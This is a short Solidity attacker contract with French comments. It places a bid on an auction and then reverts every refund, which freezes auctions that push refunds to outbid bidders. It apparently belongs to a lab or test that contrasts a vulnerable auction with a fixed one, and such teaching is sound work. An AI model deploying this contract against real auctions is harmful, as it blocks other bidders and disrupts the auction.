// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface IAuction {
    function bid() external payable;
}

/// @title Enchérisseur qui refuse d'être remboursé
/// @notice Le même contrat vise les deux enchères : seule la version vulnérable se bloque.
contract DosAttacker {
    function placeBid(address auction) external payable {
        IAuction(auction).bid{value: msg.value}();
    }

    receive() external payable {
        revert("Refund refused");
    }
}
